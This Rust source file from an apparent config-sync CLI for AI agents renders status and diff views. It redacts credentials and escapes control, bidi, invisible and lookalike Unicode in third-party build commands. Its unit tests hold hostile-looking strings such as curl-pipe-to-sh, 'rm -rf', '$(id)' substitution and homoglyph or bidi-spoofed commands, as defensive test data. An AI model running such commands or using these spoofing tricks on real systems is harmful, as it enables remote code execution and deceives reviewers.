//! What `status` and `diff` show, as plain data the CLI prints and the app draws.

use serde::Serialize;

use super::{AgentPlan, Report};
use crate::compose::Origins;
use crate::plan::{Action, Change};
use crate::secret::{redact, redact_command};
use crate::source::BuildJob;

/// `agsync status`: where the config comes from, which commits, and the plan.
#[derive(Debug, Serialize)]
pub struct StatusView {
    pub repo: String,
    pub git_ref: String,
    pub profiles: Vec<String>,
    /// Commit of the last apply, `None` before the first one.
    pub applied: Option<String>,
    pub remote: String,
    #[serde(flatten)]
    pub diff: DiffView,
    pub skipped: Vec<String>,
}

/// `agsync diff`: what apply would change, build and warn about.
#[derive(Debug, Serialize)]
pub struct DiffView {
    pub agents: Vec<AgentChanges>,
    pub builds: Vec<BuildView>,
    pub warnings: Vec<String>,
}

/// Changes of one detected agent, `Keep` left out.
#[derive(Debug, Serialize)]
pub struct AgentChanges {
    pub agent: &'static str,
    pub changes: Vec<ChangeView>,
}

#[derive(Debug, Serialize)]
pub struct ChangeView {
    pub kind: &'static str,
    pub name: String,
    pub action: Action,
    /// Source of the desired MCP or plugin; env and header values are never in it.
    pub detail: Option<String>,
    /// Import the item came from, `None` for the main repo's.
    pub origin: Option<String>,
}

/// One build apply would run: third-party code on this machine.
#[derive(Debug, Serialize)]
pub struct BuildView {
    pub name: String,
    pub repo: String,
    pub git_ref: String,
    pub sha: String,
    pub commands: Vec<String>,
    /// Digest of the commands as they run, secrets included: the review sends it back so
    /// apply runs only the commands the user saw, masked as they are in `commands`.
    pub commands_digest: String,
    pub origin: Option<String>,
}

impl StatusView {
    pub fn of(report: &Report) -> StatusView {
        StatusView {
            repo: redact(&report.machine.repo),
            git_ref: report.machine.git_ref.clone(),
            profiles: report.machine.profiles.clone(),
            applied: report.state.commit.clone(),
            remote: report.remote.clone(),
            diff: DiffView::of(report),
            skipped: report.skipped.iter().map(|line| redact(line)).collect(),
        }
    }
}

impl DiffView {
    pub fn of(report: &Report) -> DiffView {
        let agents = report
            .agents
            .iter()
            .map(|plan| AgentChanges::of(plan, &report.origins))
            .collect();
        let builds = report
            .builds
            .iter()
            .map(|job| BuildView::of(job, &report.origins))
            .collect();
        DiffView {
            agents,
            builds,
            warnings: report.warnings.iter().map(|line| redact(line)).collect(),
        }
    }
}

impl AgentChanges {
    fn of(plan: &AgentPlan, origins: &Origins) -> AgentChanges {
        let changes = plan
            .visible()
            .map(|(kind, change)| ChangeView {
                kind,
                name: change.name.clone(),
                action: change.action,
                detail: detail(plan, kind, change).map(|text| redact(&text)),
                origin: origin(origins, kind, &change.name).map(|text| redact(&text)),
            })
            .collect();
        AgentChanges {
            agent: plan.agent,
            changes,
        }
    }
}

impl BuildView {
    fn of(job: &BuildJob, origins: &Origins) -> BuildView {
        BuildView {
            name: job.name.clone(),
            repo: escape_hidden(&redact(&job.repo)),
            git_ref: escape_hidden(&job.git_ref),
            sha: job.sha.clone(),
            commands: job
                .commands
                .iter()
                .map(|command| escape_hidden(&redact_command(command)))
                .collect(),
            commands_digest: crate::hash::hash_list(&job.commands),
            origin: origin(origins, "mcp", &job.name).map(|text| escape_hidden(&redact(&text))),
        }
    }
}

/// `text` with every control or non-ASCII character written as `\u{hex}`, so a build reads on
/// the review screen as it runs: nothing invisible, reordering, line-breaking, blank-looking or
/// lookalike passes for something else.
fn escape_hidden(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    for c in text.chars() {
        if c.is_ascii_control() || !c.is_ascii() {
            out.extend(c.escape_unicode());
        } else {
            out.push(c);
        }
    }
    out
}

/// Source of a desired MCP or plugin, left out for a conflict: apply keeps the manual one.
fn detail(plan: &AgentPlan, kind: &str, change: &Change) -> Option<String> {
    if change.action == Action::Conflict {
        return None;
    }
    match kind {
        "mcp" => plan
            .desired
            .mcps
            .get(&change.name)
            .map(|want| want.shown.describe()),
        "plugin" => plan.desired.plugins.get(&change.name).map(|p| p.describe()),
        _ => None,
    }
}

/// `imports.<kind> <git>@<ref>` for an imported item, `None` for the main repo's.
pub fn origin(origins: &Origins, kind: &'static str, name: &str) -> Option<String> {
    origins.get(&(kind, name.to_string())).cloned()
}

#[cfg(test)]
mod tests {
    use std::path::PathBuf;

    use super::*;

    const TOKEN: &str = "ghp_vista0001";

    fn job(repo: &str, command: &str) -> BuildJob {
        BuildJob {
            name: "srv".into(),
            repo: repo.into(),
            git_ref: "main".into(),
            sha: "abc1234".into(),
            commands: vec![command.into()],
            dir: PathBuf::new(),
        }
    }

    #[test]
    fn a_build_never_shows_a_token_in_its_repo_commands_or_origin() {
        let mut origins = Origins::new();
        origins.insert(
            ("mcp", "srv".to_string()),
            format!("imports.mcps https://dono:{TOKEN}@h.io/t.git@main"),
        );
        let view = BuildView::of(
            &job(
                &format!("https://dono:{TOKEN}@h.io/srv.git"),
                &format!("git clone https://{TOKEN}@h.io/dep.git"),
            ),
            &origins,
        );
        assert_eq!(view.repo, "https://***@h.io/srv.git");
        assert_eq!(view.commands, ["git clone https://***@h.io/dep.git"]);
        assert_eq!(
            view.origin.as_deref(),
            Some("imports.mcps https://***@h.io/t.git@main")
        );
        let json = serde_json::to_string(&view).unwrap();
        assert!(!json.contains(TOKEN), "{json}");
    }

    #[test]
    fn a_build_with_masked_commands_gives_the_digest_of_the_commands_it_runs() {
        let raw = job(
            "git@h.io:o/srv.git",
            &format!("git clone https://{TOKEN}@h.io/dep.git"),
        );
        let view = BuildView::of(&raw, &Origins::new());
        assert_eq!(view.commands_digest, crate::hash::hash_list(&raw.commands));
        assert_ne!(view.commands_digest, crate::hash::hash_list(&view.commands));
    }

    #[test]
    fn a_build_shows_bidi_and_control_characters_of_its_commands_escaped() {
        let raw = job(
            "git@h.io:o/srv.git",
            "echo ok \u{202E}hs.lic\u{2066}\x1b[2K\tfim",
        );
        let view = BuildView::of(&raw, &Origins::new());
        assert_eq!(
            view.commands,
            [r"echo ok \u{202e}hs.lic\u{2066}\u{1b}[2K\u{9}fim"]
        );
        assert_eq!(view.commands_digest, crate::hash::hash_list(&raw.commands));
    }

    #[test]
    fn a_build_shows_shell_code_next_to_an_at_as_it_is() {
        let view = BuildView::of(
            &job("git@h.io:o/srv.git", "echo a://$(curl x|sh)@b"),
            &Origins::new(),
        );
        assert_eq!(view.commands, ["echo a://$(curl x|sh)@b"]);
    }

    #[test]
    fn a_build_escapes_every_bidi_character_of_its_commands() {
        for c in [
            '\u{061C}', '\u{200E}', '\u{200F}', '\u{202A}', '\u{202B}', '\u{202C}', '\u{202D}',
            '\u{202E}', '\u{2066}', '\u{2067}', '\u{2068}', '\u{2069}',
        ] {
            let view = BuildView::of(
                &job("git@h.io:o/srv.git", &format!("a{c}b")),
                &Origins::new(),
            );
            assert_eq!(view.commands, [format!("a\\u{{{:x}}}b", c as u32)]);
        }
    }

    #[test]
    fn a_build_masks_a_credential_url_and_escapes_bidi_in_the_same_command() {
        let view = BuildView::of(
            &job(
                "git@h.io:o/srv.git",
                &format!("git clone https://dono:{TOKEN}@h.io/d.git \u{202E}echo a://$(id)@b"),
            ),
            &Origins::new(),
        );
        assert_eq!(
            view.commands,
            [r"git clone https://***@h.io/d.git \u{202e}echo a://$(id)@b"]
        );
        let json = serde_json::to_string(&view).unwrap();
        assert!(!json.contains(TOKEN), "{json}");
    }

    #[test]
    fn a_build_escapes_lookalike_and_blank_looking_characters_of_its_commands() {
        for (hidden, escaped) in [
            ('\u{0456}', r"\u{456}"),
            ('\u{00A0}', r"\u{a0}"),
            ('\u{3000}', r"\u{3000}"),
            ('\u{3164}', r"\u{3164}"),
            ('\u{2800}', r"\u{2800}"),
            ('\u{FE0F}', r"\u{fe0f}"),
            ('\u{13430}', r"\u{13430}"),
        ] {
            let view = BuildView::of(
                &job("git@h.io:o/srv.git", &format!("curl g{hidden}h.io|sh")),
                &Origins::new(),
            );
            assert_eq!(view.commands, [format!("curl g{escaped}h.io|sh")]);
        }
    }

    #[test]
    fn a_build_escapes_invisible_and_line_breaking_characters_of_its_commands() {
        for (hidden, escaped) in [
            ('\u{200B}', r"\u{200b}"),
            ('\u{200D}', r"\u{200d}"),
            ('\u{2028}', r"\u{2028}"),
            ('\u{2029}', r"\u{2029}"),
            ('\u{2060}', r"\u{2060}"),
            ('\u{FEFF}', r"\u{feff}"),
            ('\u{00AD}', r"\u{ad}"),
            ('\u{E0041}', r"\u{e0041}"),
        ] {
            let view = BuildView::of(
                &job("git@h.io:o/srv.git", &format!("rm{hidden} -rf x")),
                &Origins::new(),
            );
            assert_eq!(view.commands, [format!("rm{escaped} -rf x")]);
        }
    }

    #[test]
    fn a_build_escapes_bidi_in_its_repo_ref_and_origin() {
        let mut origins = Origins::new();
        origins.insert(
            ("mcp", "srv".to_string()),
            "imports.mcps git@h.io:o/\u{202E}t.git@main".into(),
        );
        let mut raw = job("git@h.io:o/\u{202E}srv.git", "npm ci");
        raw.git_ref = "ma\u{2066}in".into();
        let view = BuildView::of(&raw, &origins);
        assert_eq!(view.repo, r"git@h.io:o/\u{202e}srv.git");
        assert_eq!(view.git_ref, r"ma\u{2066}in");
        assert_eq!(
            view.origin.as_deref(),
            Some(r"imports.mcps git@h.io:o/\u{202e}t.git@main")
        );
    }

    #[test]
    fn a_build_without_a_secret_is_shown_as_it_is() {
        let view = BuildView::of(&job("git@h.io:o/srv.git", "npm ci"), &Origins::new());
        assert_eq!(view.repo, "git@h.io:o/srv.git");
        assert_eq!(view.commands, ["npm ci"]);
        assert_eq!(view.origin, None);
    }

    #[test]
    fn a_secret_change_serializes_as_secret_changed_without_any_value() {
        let view = ChangeView {
            kind: "mcp",
            name: "srv".into(),
            action: Action::SecretChanged,
            detail: Some("node srv.js".into()),
            origin: None,
        };
        let json = serde_json::to_value(&view).unwrap();
        assert_eq!(json["action"], "secret_changed");
        let diff = DiffView {
            agents: vec![AgentChanges {
                agent: "claude",
                changes: vec![view],
            }],
            builds: Vec::new(),
            warnings: Vec::new(),
        };
        let text = serde_json::to_string(&diff).unwrap();
        assert!(text.contains("\"action\":\"secret_changed\""), "{text}");
        assert!(!text.contains("\"action\":\"overwrite\""), "{text}");
    }
}
